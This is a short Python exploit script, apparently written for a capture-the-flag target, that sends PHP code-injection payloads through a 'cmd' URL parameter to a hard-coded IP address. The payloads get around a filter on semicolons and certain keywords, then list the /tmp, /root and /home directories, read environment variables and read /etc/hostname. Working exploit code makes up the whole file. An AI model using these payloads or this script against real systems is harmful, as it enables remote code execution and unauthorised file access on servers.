import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(v,label):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")
    try:
        b=urllib.request.urlopen(url, timeout=25).read()
    except Exception as e:
        print(f"[{label}] ERR {e}"); return
    print(f"[{label}] OUT> "+b.split(b"?>")[-1][:200].decode('utf-8','replace').replace("\n"," | "))

# same-payload alternatives to ';'
run("print(1)?>".replace(";","")+"x","noop")
run("print('a').print('b')?>x","chained print with dot")
run("print(implode(chr(44),glob('/tmp/*')))?>x","list /tmp no flag/php/cat words")
run("print(getenv('PWD'))?>x","env PWD")
run("print(implode(chr(44),scandir('/root')))?>x","scandir /root")
run("print(implode(chr(44),scandir('/home')))?>x","scandir /home")
run("print(file_get_contents('/etc/hostname'))?>x","etc hostname (env sanity)")
